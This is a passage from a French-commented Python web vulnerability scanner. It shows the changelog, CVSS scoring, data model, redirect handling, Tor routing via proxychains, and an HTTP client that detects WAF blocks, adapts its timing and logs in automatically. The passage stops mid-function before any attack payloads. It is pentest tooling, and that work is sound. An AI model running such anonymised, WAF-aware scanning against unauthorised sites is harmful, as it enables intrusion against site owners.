#!/usr/bin/env python3
"""
╦ ╦╔═╗╔╗ ╦  ╦╦ ╦╔╗╔╔╦╗╔═╗╦═╗  ╔═╗╦
║║║║╣ ╠╩╗╚╗╔╝╠═╣║║║ ║ ║╣ ╠╦╝  ╠═╣║
╚╩╝╚═╝╚═╝ ╚╝ ╩ ╩╝╚╝ ╩ ╚═╝╩╚═  ╩ ╩╩
Web Vuln Hunter v9.0 — AI-Powered Intelligent Scanner (High Performance)
=======================================================

Changelog v9.0 :
  • NOUVEAU: Suivi des redirects 301/302/307/308 jusqu'à l'URL réelle
  • NOUVEAU: Filtrage intelligent des codes 301/302 (ne pas compter comme vulnérabilités sauf open_redirect confirmé)
  • NOUVEAU: Champ final_url pour chaque finding contenant l'URL réelle après redirects
  • NOUVEAU: Affichage des URLs réelles dans les rapports HTML, JSON, Markdown et TXT
  • AMÉLIORÉ: Détection open_redirect plus précise avec follow_redirects()
  • v8.0: LFI / Path Traversal, Command Injection, HTTP Smuggling, Prototype Pollution
  • v8.0: SQLi Error-Based, GraphQL Introspection, WebSocket Security, Scan authentifié

Changelog v8.0 :
  • NOUVEAU: LFI / Path Traversal — traversée de chemin sur les params GET
  • NOUVEAU: Command Injection — détection OS cmd injection (;|`$())
  • NOUVEAU: HTTP Request Smuggling — tests CL.TE / TE.CL
  • NOUVEAU: Prototype Pollution — détection côté client dans le JS
  • NOUVEAU: SQLi Error-Based — détection SQLi par messages d'erreur
  • NOUVEAU: GraphQL Introspection + Batching abuse
  • NOUVEAU: WebSocket Security Testing — origin bypass, auth check
  • NOUVEAU: Scan authentifié — login automatique avant scan (--auth-*)
  • NOUVEAU: Scoring CVSS v3.1 réel par finding
  • NOUVEAU: Rapport Markdown exportable (report.md)
  • NOUVEAU: Mode API — sortie JSON structurée uniquement (--api-mode)
  • v7.1: CSRF Detection, Directory Listing, XXE
  • v7.0: SSRF corrigé, port scan, CVE_DB étendue, HPP, XSS réfléchi

Fonctionnalités avancées :
  • Crawl concurrent avec ThreadPool (5-15x plus rapide)
  • Connection pooling HTTP (requests.Session)
  • Token bucket rate limiter (non-blocking)
  • Cache de réponses HTTP
  • Génération dynamique de wordlist à partir du contenu crawlé
  • Détection de CVE par fingerprint de version
  • Chaînage de vulnérabilités (corrélation automatique)
  • Scoring CVSS v3.1 réel par finding
  • Détection de subdomain takeover
  • Tests SSRF / SSTI / IDOR / LFI / CMDi / Smuggling
  • Tests CSRF / XXE / Directory Listing / Prototype Pollution
  • GraphQL introspection + WebSocket security
  • Scan authentifié (cookie/form login)
  • Rate limiting adaptatif (s'ajuste au WAF en temps réel)
  • Rapport HTML + JSON + Markdown + mode API
  • Analyse IA (optionnel, via API Claude)

Usage:
  python3 webvulnhunter.py -t https://cible.com
  python3 webvulnhunter.py -t https://cible.com --ai-report
  python3 webvulnhunter.py -t https://cible.com --deep --no-tor
  python3 webvulnhunter.py -t https://cible.com --modules recon,crawl,vulns,fuzz
  python3 webvulnhunter.py -t https://cible.com --auth-url /login --auth-user admin --auth-pass secret
  python3 webvulnhunter.py -t https://cible.com --api-mode

⚠️  UNIQUEMENT sur des cibles autorisées (pentest / bug bounty).
"""

import sys, os, re, json, time, socket, ssl, signal, shutil, argparse
import hashlib, subprocess, urllib.request, urllib.error, urllib.parse
import struct, base64, hmac as _hmac
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone
from pathlib import Path
from dataclasses import dataclass, field
from typing import Optional, Set, Dict, List, Tuple
from collections import Counter, defaultdict, deque
import html.parser
import asyncio
import threading

# ── Performance: optional async HTTP ──
try:
    import aiohttp
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False

# ── Performance: optional requests for connection pooling ──
try:
    import requests as _requests
    from requests.adapters import HTTPAdapter
    try:
        from urllib3.util.retry import Retry as _Retry
    except ImportError:
        _Retry = None
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

# ── Playwright browser automation ──
try:
    from playwright.sync_api import sync_playwright, TimeoutError as PWTimeout
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

# ══════════════════════════════════════════════════════════════════
# COULEURS & LOGGING
# ══════════════════════════════════════════════════════════════════
class X:
    R="\033[91m"; G="\033[92m"; Y="\033[93m"; B="\033[94m"
    M="\033[95m"; CY="\033[96m"; W="\033[0m"; BD="\033[1m"
    DIM="\033[2m"; IT="\033[3m"; UL="\033[4m"
    BG_R="\033[41m"; BG_G="\033[42m"; BG_Y="\033[43m"; BG_B="\033[44m"

_log_file = None
def _strip_ansi(s): return re.sub(r'\033\[[0-9;]*m', '', s)
def _log_write(s):
    if _log_file:
        _log_file.write(_strip_ansi(s) + "\n"); _log_file.flush()

def _console_print(*args, **kwargs):
    """En --api-mode, stdout doit rester réservé au JSON final (cf. set_api_mode) : tout affichage
    humain (logs, progression, résumés) part sur stderr, pas sur stdout, pour ne jamais polluer la
    sortie JSON structurée — y compris quand le texte affiché contient lui-même des accolades
    (extraits de code JS/CSS cités dans un finding, par ex.)."""
    kwargs.setdefault("file", sys.stderr if _api_mode else sys.stdout)
    print(*args, **kwargs)

def log_info(m):  s=f"  {X.CY}[*]{X.W} {m}"; _console_print(s); _log_write(s)
def log_ok(m):    s=f"  {X.G}[+]{X.W} {m}"; _console_print(s); _log_write(s)
def log_warn(m):  s=f"  {X.Y}[!]{X.W} {m}"; _console_print(s); _log_write(s)
def log_fail(m):  s=f"  {X.R}[-]{X.W} {m}"; _console_print(s); _log_write(s)
def log_crit(m):  s=f"  {X.BG_R}{X.BD} !! {X.W} {m}"; _console_print(s); _log_write(s)
def log_section(t):
    s=f"\n{X.BD}{X.CY}{'═'*60}\n  {t}\n{'═'*60}{X.W}"; _console_print(s); _log_write(s)
def log_sub(t):
    s=f"\n  {X.BD}{X.Y}── {t} ──{X.W}"; _console_print(s); _log_write(s)
def log_vuln(sev, m, detail="", evidence=""):
    colors = {"CRITIQUE":X.R,"HAUT":X.R,"MOYEN":X.Y,"BAS":X.CY,"INFO":X.DIM}
    c = colors.get(sev, X.W)
    s = f"  {c}[{sev}]{X.W} {m}"; _console_print(s); _log_write(s)
    if detail: _console_print(f"       {X.DIM}{detail}{X.W}")
    if evidence: _console_print(f"       {X.IT}→ {evidence[:500]}{X.W}")

def log_verbose(m):
    """Affiché seulement si --verbose/-v. Détails temps-réel des tests en cours."""
    if _VERBOSE:
        s = f"  {X.DIM}[~]{X.W} {m}"; _console_print(s); _log_write(s)


# ══════════════════════════════════════════════════════════════════
# API MODE & VERBOSE & CVSS v3.1
# ══════════════════════════════════════════════════════════════════
_api_mode = False
_VERBOSE   = False   # -v / --verbose : affiche les détails de chaque test en direct

def set_api_mode(enabled):
    global _api_mode
    _api_mode = enabled

def set_verbose(enabled):
    global _VERBOSE
    _VERBOSE = enabled

# CVSS v3.1 base score calculator (simplified but accurate)
CVSS_PRESETS = {
    # (AV, AC, PR, UI, S, C, I, A) → base score
    # Network/Low/None/None/Unchanged/High/High/High = 9.8
    "CRITIQUE_RCE":     9.8,   # Full RCE, no auth
    "CRITIQUE_SQLI":    9.8,   # SQL injection full dump
    "CRITIQUE_XXE":     9.1,   # XXE file read + SSRF
    "CRITIQUE_SSRF":    9.1,   # SSRF to internal
    "CRITIQUE_SSTI":    9.8,   # SSTI → RCE
    "CRITIQUE_LEAK":    9.1,   # Credentials exposed
    "CRITIQUE_TAKEOVER":9.8,   # Subdomain takeover
    "HAUT_XSS":         6.1,   # Reflected XSS
    "HAUT_SQLI":        8.6,   # Error-based SQLi
    "HAUT_LFI":         7.5,   # Local file inclusion
    "HAUT_CMDI":        9.8,   # Command injection
    "HAUT_CORS":        7.5,   # CORS with credentials
    "HAUT_REDIRECT":    6.1,   # Open redirect
    "HAUT_CSRF":        8.0,   # CSRF on sensitive action
    "HAUT_SMUGGLE":     8.1,   # HTTP Request Smuggling
    "HAUT_DIRLIST":     5.3,   # Dir listing with sensitive files
    "HAUT_JWT":         7.5,   # JWT alg:none
    "HAUT_HOST":        6.1,   # Host header injection
    "HAUT_CRLF":        6.1,   # CRLF injection
    "HAUT_IDOR":        6.5,   # IDOR with PII
    "CRITIQUE_IDOR":    8.8,   # IDOR exposing sensitive PII
    "HAUT_CACHE":       8.1,   # Cache poisoning
    "HAUT_NOSQL":       8.6,   # NoSQL injection
    "HAUT_JWT_NONE":    9.1,   # JWT alg:none auth bypass
    "HAUT_JWT_WEAK":    8.8,   # JWT weak secret
    "HAUT_GRAPHQL":     7.5,   # GraphQL introspection
    "CRITIQUE_BREACH":  9.1,   # Credentials leaked in breach DB
    "HAUT_BREACH":      7.5,   # Domain referenced in paste dump
    "MOYEN_CSRF":       5.4,   # CSRF on login
    "MOYEN_COOKIE":     5.3,   # Cookie without flags
    "MOYEN_HEADER":     5.3,   # Missing security header
    "MOYEN_HPP":        5.3,   # HTTP parameter pollution
    "MOYEN_INFO":       5.3,   # Info disclosure
    "MOYEN_DIRLIST":    5.3,   # Dir listing, no sensitive
    "MOYEN_PROTO":      6.1,   # Prototype pollution
    "MOYEN_WS":         5.3,   # WebSocket issues
    "BAS_INFO":         3.1,   # Minor info leak
    "INFO":             0.0,
}

def _cvss_for_finding(finding):
    """Calcule un score CVSS v3.1 réaliste pour un finding.

    Logique: catégorie en priorité (stable), titre en fallback pour les
    catégories génériques (vuln, header, file/dir/secret).
    """
    if finding.cvss > 0:
        return finding.cvss

    cat = finding.category
    sev = finding.severity
    t   = finding.title.lower()

    # ── Catégories spécifiques : mapping direct ──────────────────────
    if cat == "xxe":       return CVSS_PRESETS["CRITIQUE_XXE"]
    if cat == "takeover":  return CVSS_PRESETS["CRITIQUE_TAKEOVER"]
    if cat == "smuggling": return CVSS_PRESETS["HAUT_SMUGGLE"]
    if cat == "prototype": return CVSS_PRESETS["MOYEN_PROTO"]
    if cat == "websocket": return CVSS_PRESETS["MOYEN_WS"]
    if cat == "cookie":    return CVSS_PRESETS["MOYEN_COOKIE"]
    if cat == "error":     return CVSS_PRESETS["MOYEN_INFO"]
    if cat == "xss":       return CVSS_PRESETS["HAUT_XSS"]
    if cat == "cache":     return CVSS_PRESETS["HAUT_CACHE"]

    if cat == "cors":
        return CVSS_PRESETS["HAUT_CORS"]

    if cat == "csrf":
        return CVSS_PRESETS["HAUT_CSRF"] if sev == "HAUT" else CVSS_PRESETS["MOYEN_CSRF"]

    if cat == "dirlist":
        return CVSS_PRESETS["HAUT_DIRLIST"] if sev == "HAUT" else CVSS_PRESETS["MOYEN_DIRLIST"]

    if cat == "idor":
        return CVSS_PRESETS["CRITIQUE_IDOR"] if sev == "CRITIQUE" else CVSS_PRESETS["HAUT_IDOR"]

    if cat == "graphql":
        return CVSS_PRESETS["HAUT_GRAPHQL"] if sev == "HAUT" else CVSS_PRESETS["MOYEN_WS"]

    if cat == "jwt":
        if "alg:none" in t or "alg none" in t or "none" in t: return CVSS_PRESETS["HAUT_JWT_NONE"]
        if "faible" in t or "weak" in t or "secret" in t:     return CVSS_PRESETS["HAUT_JWT_WEAK"]
        return CVSS_PRESETS["HAUT_JWT"]

    if cat == "lfi":
        # CRITIQUE si le fichier est effectivement lu (traversal confirmé)
        return CVSS_PRESETS["CRITIQUE_LEAK"] if sev == "CRITIQUE" else CVSS_PRESETS["HAUT_LFI"]

    if cat == "cmdi":
        return CVSS_PRESETS["HAUT_CMDI"]  # 9.8 — équivalent RCE

    if cat == "sqli":
        return CVSS_PRESETS["CRITIQUE_SQLI"] if sev == "CRITIQUE" else CVSS_PRESETS["HAUT_SQLI"]

    # ── Catégories génériques : affinage par titre ───────────────────
    if cat in ("vuln", "bypass", "wayback", "metasploit", "wapiti", "nuclei", "nikto"):
        if "rce" in t or "remote code" in t or "ssti" in t:    return CVSS_PRESETS["CRITIQUE_RCE"]
        if "ssrf" in t and ("confirmé" in t or "confirmed" in t): return CVSS_PRESETS["CRITIQUE_SSRF"]
        if "sqli" in t or "sql injection" in t:
            return CVSS_PRESETS["CRITIQUE_SQLI"] if "blind" in t else CVSS_PRESETS["HAUT_SQLI"]
        if "xss" in t:                                          return CVSS_PRESETS["HAUT_XSS"]
        if "host header" in t:                                  return CVSS_PRESETS["HAUT_HOST"]
        if "crlf" in t:                                         return CVSS_PRESETS["HAUT_CRLF"]
        if "redirect" in t:                                     return CVSS_PRESETS["HAUT_REDIRECT"]
        if "hpp" in t or "parameter pollution" in t:            return CVSS_PRESETS["MOYEN_HPP"]
        if "ssrf" in t:                                         return CVSS_PRESETS["MOYEN_INFO"]

    if cat in ("file", "dir", "secret"):
        sensitive_kw = ("phpinfo", ".env", ".git", "id_rsa", "aws", "private key",
                        "backup", "dump", "credential", "password", "token", "api_key")
        if any(kw in t for kw in sensitive_kw): return CVSS_PRESETS["CRITIQUE_LEAK"]
        return CVSS_PRESETS["HAUT_DIRLIST"]

    if cat == "header":
        return CVSS_PRESETS["MOYEN_HEADER"] if sev in ("HAUT", "MOYEN") else CVSS_PRESETS["BAS_INFO"]

    # ── Fallback par sévérité ────────────────────────────────────────
    _sev_defaults = {
        "CRITIQUE": 9.0, "HAUT": 7.5, "MOYEN": 5.0,
        "BAS": CVSS_PRESETS["BAS_INFO"], "INFO": CVSS_PRESETS["INFO"],
    }
    return _sev_defaults.get(sev, 5.0)


# ══════════════════════════════════════════════════════════════════
# DATA MODEL
# ══════════════════════════════════════════════════════════════════
@dataclass
class Finding:
    severity: str; category: str; title: str
    detail: str = ""; evidence: str = ""; url: str = ""
    param: str = ""; remediation: str = ""; cvss: float = 0.0
    chain_id: str = ""  # Pour le chaînage
    final_url: str = ""  # URL réelle après suivi des redirects

@dataclass
class Endpoint:
    """Endpoint découvert par le crawler."""
    url: str; method: str = "GET"; params: list = field(default_factory=list)
    source: str = ""; content_type: str = ""; status: int = 0
    is_api: bool = False; is_form: bool = False
    auth_required: bool = False

@dataclass
class TechFingerprint:
    name: str; version: str = ""; confidence: int = 0  # 0-100
    cves: list = field(default_factory=list)

@dataclass
class ScanState:
    target: str = ""; domain: str = ""; base_url: str = ""
    output_dir: str = "./results"
    findings: list = field(default_factory=list)
    technologies: list = field(default_factory=list)  # List[TechFingerprint]
    waf_detected: str = ""; waf_aggressiveness: int = 0  # 0-10
    open_ports: list = field(default_factory=list)
    subdomains: list = field(default_factory=list)
    endpoints: list = field(default_factory=list)  # List[Endpoint]
    js_files: list = field(default_factory=list)
    emails: set = field(default_factory=set)
    crawled_urls: set = field(default_factory=set)
    # Intelligence
    discovered_words: set = field(default_factory=set)  # Mots extraits du contenu
    discovered_params: set = field(default_factory=set)
    discovered_api_paths: set = field(default_factory=set)
    cookies: dict = field(default_factory=dict)
    # Stack
    is_wordpress: bool = False; is_php: bool = False
    is_java: bool = False; is_dotnet: bool = False
    is_python: bool = False; is_node: bool = False
    has_api: bool = False; server_header: str = ""
    cms: str = ""; framework: str = ""
    # Adaptive
    avg_response_time: float = 0.0
    blocked_count: int = 0
    total_requests: int = 0

    def add(self, f: Finding):
        self.findings.append(f)
        log_vuln(f.severity, f.title, f.detail, f.evidence)

    def risk_score(self):
        """Score de risque global 0-100, sur une courbe w/(w+K) qui ne sature plus (l'ancienne
        somme pondérée bornée à 100 saturait dès ~4 findings HAUT ou 2 findings CRITIQUE, ce qui
        rendait le score identique entre un scan à 10 findings et un scan à 1500 findings).
        K=200 : un poids pondéré de 200 (ex. 8 findings HAUT, ou 2 CRITIQUE + quelques MOYEN)
        atteint déjà 50/100 ; il faut un volume nettement plus important pour approcher 100,
        ce qui laisse le score discriminer entre scans sur toute la plage."""
        weights = {"CRITIQUE": 25, "HAUT": 15, "MOYEN": 5, "BAS": 2, "INFO": 0}
        weighted = sum(weights.get(f.severity, 0) for f in self.findings)
        if weighted <= 0:
            return 0
        k = 200
        return round(100 * weighted / (weighted + k))

    def stats(self):
        c = Counter(f.severity for f in self.findings)
        return dict(c)


# ══════════════════════════════════════════════════════════════════
# REDIRECT FOLLOWER — Suivre les redirects jusqu'à l'URL réelle
# ══════════════════════════════════════════════════════════════════
def follow_redirects(url: str, http_client, max_redirects: int = 5, timeout: int = 10) -> str:
    """
    Suivre les redirects (301/302/307/308) jusqu'à l'URL réelle.
    Retourne l'URL finale après suivi de tous les redirects.
    """
    if not url or not http_client:
        return url

    current_url = url
    redirects_followed = 0
    visited = set()

    while redirects_followed < max_redirects:
        # Éviter les boucles infinies
        if current_url in visited:
            log_verbose(f"  [redirect] Boucle détectée à {current_url}")
            return current_url
        visited.add(current_url)

        # Faire une requête avec follow_redirects=False pour capturer l'en-tête Location
        resp = http_client.get(current_url, timeout=timeout, retries=0, follow_redirects=False)

        if not resp:
            return current_url

        status = resp.get("status", 200)

        # Si ce n'est pas un redirect, on a trouvé l'URL finale
        if status not in (301, 302, 303, 307, 308):
            return current_url

        # Chercher l'en-tête Location
        location = resp.get("headers", {}).get("Location", "")
        if not location:
            # Pas de Location header, on retourne l'URL actuelle
            return current_url

        # Résoudre les URLs relatives
        current_url = urllib.parse.urljoin(current_url, location)
        redirects_followed += 1

        log_verbose(f"  [redirect] {status} → {current_url[:80]}")

    # Limite de redirects atteinte
    if redirects_followed >= max_redirects:
        log_verbose(f"  [redirect] Limite de {max_redirects} redirects atteinte")

    return current_url


# ══════════════════════════════════════════════════════════════════
# TOR MANAGER (simplifié)
# ══════════════════════════════════════════════════════════════════
class TorManager:
    """Pas de pool Tor applicatif : quand Tor est actif, le routage est assuré au niveau OS par
    proxychains, qui encadre tout le process Python de façon transparente (chaque connexion
    socket, qu'elle vienne de `requests`, `urllib` ou d'un socket brut, est interceptée) —
    soit par penforge (un port Tor loué par étape, cf. pentest/tor.py + pentest/proxy.py côté
    penforge : `proxychains4 -f <conf> python3 scanvulns.py ...`), soit manuellement par
    l'utilisateur en lançant ce script sous `proxychains4 python3 scanvulns.py ...`. Cette classe
    ne porte donc plus que le flag `enabled`, utilisé pour adapter les timeouts/la concurrence à
    la latence Tor — plus de spawn d'instances, plus de sélection de proxy par requête, plus de
    renouvellement de circuit applicatif (déjà géré par le superviseur sur détection de 429, cf.
    runner.run() côté penforge)."""
    def __init__(self, enabled=True):
        self.enabled = enabled

    def start(self):
        if self.enabled:
            log_info("Tor supposé actif en amont (proxychains) — aucune gestion applicative ici")
        return self.enabled


# ══════════════════════════════════════════════════════════════════
# HTTP INTELLIGENT — Adaptatif avec détection de blocage
# ══════════════════════════════════════════════════════════════════
class SmartHTTP:
    def __init__(self, tor: TorManager):
        self.tor = tor
        self.ua = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36")
        self._baseline_404 = None
        self._block_signatures = []
        self._adaptive_delay = 0.0
        self._consecutive_blocks = 0
        self._request_times = []
        self._cache = {}          # URL → response cache
        self._cache_lock = threading.Lock()
        self._cache_hits = 0
        self._session = None      # requests.Session for connection pooling
        self._semaphore = threading.Semaphore(50)  # Max concurrent requests
        self._auth_cookies = {}   # Cookies d'authentification
        self._authenticated = False
        self._socks_err_count = 0
        self._bucket: Optional['TokenBucket'] = None  # Global rate limiter
        self._bulk_mode = False   # True pendant les scans bulk (fuzz/sensitive) → supprime verbose HTTP
        self._init_session()

    def set_rate(self, rate: int):
        """Installe un rate limiter global (req/s) sur toutes les requêtes GET."""
        self._bucket = TokenBucket(rate) if rate > 0 else None
        if self._bucket:
            log_info(f"Rate limiter global: {rate} req/s")

    def authenticate(self, base_url, auth_url, username, password, cookie=None):
        """Login automatique avant scan. Supporte form login ou cookie direct."""
        log_sub("Authentification")
        if cookie:
            # Cookie direct (ex: "PHPSESSID=abc123" ou "token=xyz")
            for part in cookie.split(";"):
                if "=" in part:
                    k, v = part.strip().split("=", 1)
                    self._auth_cookies[k.strip()] = v.strip()
            if HAS_REQUESTS and self._session:
                self._session.cookies.update(self._auth_cookies)
            self._authenticated = True
            log_ok(f"Cookie d'auth injecté ({len(self._auth_cookies)} cookies)")
            return True

        # Form-based login
        login_url = auth_url if auth_url.startswith("http") else f"{base_url}{auth_url}"
        log_info(f"Login sur {login_url}")

        # 1. Récupérer la page de login (tokens CSRF)
        r = self.get(login_url, timeout=10)
        if not r:
            log_fail("Page de login inaccessible")
            return False

        # Extraire le token CSRF si présent
        csrf_token = ""
        csrf_field = ""
        body = r.get("body", "")
        for field_name in ["csrf_token", "csrfmiddlewaretoken", "_token", "authenticity_token",
                           "_csrf", "token", "nonce", "__RequestVerificationToken"]:
            m = re.search(rf'name=["\']({field_name})["\'][^>]*value=["\']([^"\']+)["\']', body, re.I)
            if not m:
                m = re.search(rf'value=["\']([^"\']+)["\'][^>]*name=["\']({field_name})["\']', body, re.I)
                if m: m = type('obj', (object,), {'group': lambda s, i: m.group(2) if i==1 else m.group(1)})()
            if m:
                csrf_field = m.group(1)
                csrf_token = m.group(2)
                break

        # Détecter les champs username/password
        user_fields = ["username", "email", "user", "login", "name", "usr", "userid"]
        pass_fields = ["password", "passwd", "pass", "pwd", "secret"]
        user_field = "username"
        pass_field = "password"
        for uf in user_fields:
            if re.search(rf'name=["\']({uf})["\']', body, re.I):
                user_field = uf; break
        for pf in pass_fields:
            if re.search(rf'name=["\']({pf})["\']', body, re.I):
                pass_field = pf; break

        # 2. POST login
        post_data = {user_field: username, pass_field: password}
        if csrf_token:
            post_data[csrf_field] = csrf_token
            log_info(f"CSRF token trouvé: {csrf_field}")

        encoded = urllib.parse.urlencode(post_data).encode()
        try:
            req = urllib.request.Request(login_url, data=encoded, headers={
                "User-Agent": self.ua,
                "Content-Type": "application/x-www-form-urlencoded",
                "Referer": login_url,
            })
            # Suivre les redirections manuellement pour capturer les cookies
            opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor())
            resp = opener.open(req, timeout=15)
            # Extraire les cookies
            for header in resp.headers.get_all("Set-Cookie") or []:
                parts = header.split(";")[0]
                if "=" in parts:
                    k, v = parts.split("=", 1)
                    self._auth_cookies[k.strip()] = v.strip()

            if self._auth_cookies:
                if HAS_REQUESTS and self._session:
                    self._session.cookies.update(self._auth_cookies)
                self._authenticated = True
                log_ok(f"Authentifié ! ({len(self._auth_cookies)} cookies)")
                return True
            else:
                log_warn("Login effectué mais aucun cookie reçu")
                return False
        except Exception as e:
            log_fail(f"Échec authentification: {e}")
            return False

    def post(self, url, data, content_type="application/x-www-form-urlencoded", timeout=10):
        """HTTP POST simple."""
        log_verbose(f"→ POST {url[:120]}")
        try:
            if isinstance(data, str):
                data = data.encode("utf-8")
            elif isinstance(data, dict):
                data = urllib.parse.urlencode(data).encode()
            headers = {"User-Agent": self.ua, "Content-Type": content_type}
            # Ajouter les cookies d'auth
            if self._auth_cookies:
                headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items())
            req = urllib.request.Request(url, data=data, headers=headers, method="POST")
            try:
                resp = urllib.request.urlopen(req, timeout=timeout)
                body = resp.read().decode(errors="replace")
                r = {"status": resp.status, "headers": dict(resp.headers),
                     "body": body, "url": resp.url, "size": len(body)}
                _p = body[:200].replace('\n', ' ').replace('\r', '').strip()
                log_verbose(f"   ← {resp.status} {len(body)}B | {_p}")
                return r
            except urllib.error.HTTPError as e:
                body = e.read().decode(errors="replace") if e.fp else ""
                r = {"status": e.code, "headers": dict(e.headers),
                     "body": body, "url": url, "size": len(body)}
                _p = body[:200].replace('\n', ' ').replace('\r', '').strip()
                log_verbose(f"   ← {e.code} {len(body)}B | {_p}")
                return r
        except Exception:
            return None

    def _init_session(self):
        """Initialize requests.Session with connection pooling if available."""
        if HAS_REQUESTS:
            self._session = _requests.Session()
            self._session.headers.update({
                "User-Agent": self.ua,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "identity",
                "Connection": "keep-alive",
            })
            adapter = HTTPAdapter(
                pool_connections=20,
                pool_maxsize=50,
                max_retries=0,  # We handle retries ourselves
            )
            self._session.mount("http://", adapter)
            self._session.mount("https://", adapter)
            self._session.verify = False
            import urllib3
            urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    def get(self, url, timeout=10, retries=2, follow_redirects=True, use_cache=False):
        """HTTP GET with connection pooling, caching, and adaptive rate limiting."""
        # Sanitisation URL — éviter les malformations (double ?, espaces, etc.)
        if url:
            url = url.replace("??", "?").replace(" ", "%20")
            # Si l'URL contient plus d'un '?', garder le premier et transformer les autres en '&'
            parts = url.split("?")
            if len(parts) > 2:
                url = parts[0] + "?" + "&".join(parts[1:])

        # Cache check
        if use_cache:
            with self._cache_lock:
                if url in self._cache:
                    self._cache_hits += 1
                    return self._cache[url]

        if self._bucket:
            self._bucket.acquire()

        log_verbose(f"→ GET {url[:120]}")
        self._semaphore.acquire()
        try:
            result = self._do_get(url, timeout, retries, follow_redirects)
        finally:
            self._semaphore.release()
        if result:
            _body = result.get('body', '') or ''
            _preview = _body[:200].replace('\n', ' ').replace('\r', '').strip()
            log_verbose(f"   ← {result.get('time',0):.2f}s {result.get('size',0)}B | {_preview}")

        if use_cache and result:
            with self._cache_lock:
                if len(self._cache) < 5000:  # Cap cache size
                    self._cache[url] = result
        return result

    def _do_get(self, url, timeout, retries, follow_redirects):
        # Augmenter les timeouts quand Tor est actif (latence réseau Tor, routée au niveau OS
        # par proxychains — cf. docstring de TorManager, plus aucune gestion SOCKS applicative).
        if self.tor.enabled:
            timeout = max(timeout, 15)

        for attempt in range(retries + 1):
            start = time.time()
            try:
                if HAS_REQUESTS and self._session:
                    return self._get_with_session(url, timeout, follow_redirects, start, attempt, retries)

                result = self._urllib_get(url, timeout, start)
                if result:
                    if self._is_blocked(result):
                        self._handle_block(); continue
                    self._consecutive_blocks = 0
                    if self._adaptive_delay: time.sleep(self._adaptive_delay)
                return result

            except urllib.error.HTTPError as e:
                try: body = e.read().decode(errors="replace")
                except Exception: body = ""
                result = {"status": e.code, "headers": dict(e.headers),
                          "body": body, "url": url, "size": len(body),
                          "time": time.time()-start}
                if e.code == 429:
                    self._handle_rate_limit(e.headers); continue
                if e.code == 403 and self._is_blocked(result):
                    self._handle_block(); continue
                return result
            except Exception as ex:
                if attempt < retries:
                    time.sleep(1.0 + attempt * 1.0)  # Plus long avec Tor
                    continue
                return None

    def _urllib_get(self, url, timeout, start):
        """GET via urllib standard — le routage Tor éventuel est transparent (proxychains au
        niveau OS), ce module n'a plus à sélectionner de proxy lui-même."""
        try:
            req = urllib.request.Request(url, headers={
                "User-Agent": self.ua,
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Accept-Encoding": "identity",
            })
            if self._auth_cookies:
                req.add_header("Cookie", "; ".join(f"{k}={v}" for k, v in self._auth_cookies.items()))
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
            body = resp.read().decode(errors="replace")
            elapsed = time.time() - start
            self._track_timing(elapsed)
            return {"status": resp.status, "headers": dict(resp.headers),
                    "body": body, "url": resp.url, "size": len(body), "time": elapsed}
        except urllib.error.HTTPError as e:
            body = e.read().decode(errors="replace") if e.fp else ""
            return {"status": e.code, "headers": dict(e.headers),
                    "body": body, "url": url, "size": len(body), "time": time.time()-start}
        except Exception:
            return None

    def _get_with_session(self, url, timeout, follow_redirects, start, attempt, retries):
        """GET via requests.Session (pooling). Le routage Tor, quand actif, est transparent
        (proxychains au niveau OS) — aucun proxy à sélectionner ici."""
        try:
            if self.tor.enabled:
                timeout = max(timeout, 15)  # Tor est lent

            resp = self._session.get(url, timeout=timeout, allow_redirects=follow_redirects)

            body = resp.text
            elapsed = time.time() - start
            self._track_timing(elapsed)

            result = {"status": resp.status_code, "headers": dict(resp.headers),
                      "body": body, "url": str(resp.url), "size": len(body),
                      "time": elapsed}

            if self._is_blocked(result):
                self._handle_block()
                return None  # caller will retry

            self._consecutive_blocks = 0
            if self._adaptive_delay:
                time.sleep(self._adaptive_delay)
            return result

        except Exception as ex:
            if attempt == 0:
                log_warn(f"Connexion échouée: {type(ex).__name__}: {str(ex)[:120]}")
            if attempt < retries:
                time.sleep(1.0 + attempt * 1.5)
            return None

    def get_batch(self, urls, timeout=8, max_workers=30, callback=None):
        """Batch GET — fetch many URLs concurrently. Returns dict url→result."""
        if self.tor.enabled:
            timeout = max(timeout, 15)
            max_workers = min(max_workers, 10)  # Tor ne supporte pas trop de concurrence
        results = {}
        with ThreadPoolExecutor(max_workers=max_workers) as pool:
            futs = {pool.submit(self.get, u, timeout, 0): u for u in urls}
            for f in as_completed(futs):
                url = futs[f]
                r = f.result()
                results[url] = r
                if callback:
                    callback(url, r)
        return results

    def _is_blocked(self, resp):
        """Détecte si la réponse est un blocage WAF."""
        if not resp: return False
        body = resp.get("body","").lower()[:2000]
        sigs = ["access denied", "blocked", "captcha", "challenge",
                "cf-chl-bypass", "attention required", "just a moment",
                "checking your browser", "ddos protection", "firewall",
                "web application firewall", "rate limit", "too many requests"]
        return any(s in body for s in sigs) or resp.get("status") == 429

    def _handle_block(self):
        # Pas de renouvellement de circuit applicatif ici : si ce script tourne sous proxychains
        # (Tor géré par penforge), la rotation sur 429 est déjà assurée par le superviseur
        # (runner.run()) qui détecte "429" dans ce flux de logs — cf. _handle_rate_limit.
        self._consecutive_blocks += 1
        delay = min(30, 2 ** self._consecutive_blocks)
        self._adaptive_delay = min(2.0, self._adaptive_delay + 0.3)
        log_warn(f"Blocage détecté — pause {delay}s (délai adapté: {self._adaptive_delay:.1f}s)")
        time.sleep(delay)

    def _handle_rate_limit(self, headers):
        retry_after = headers.get("Retry-After", "10")
        try: wait = int(retry_after)
        except Exception: wait = 10
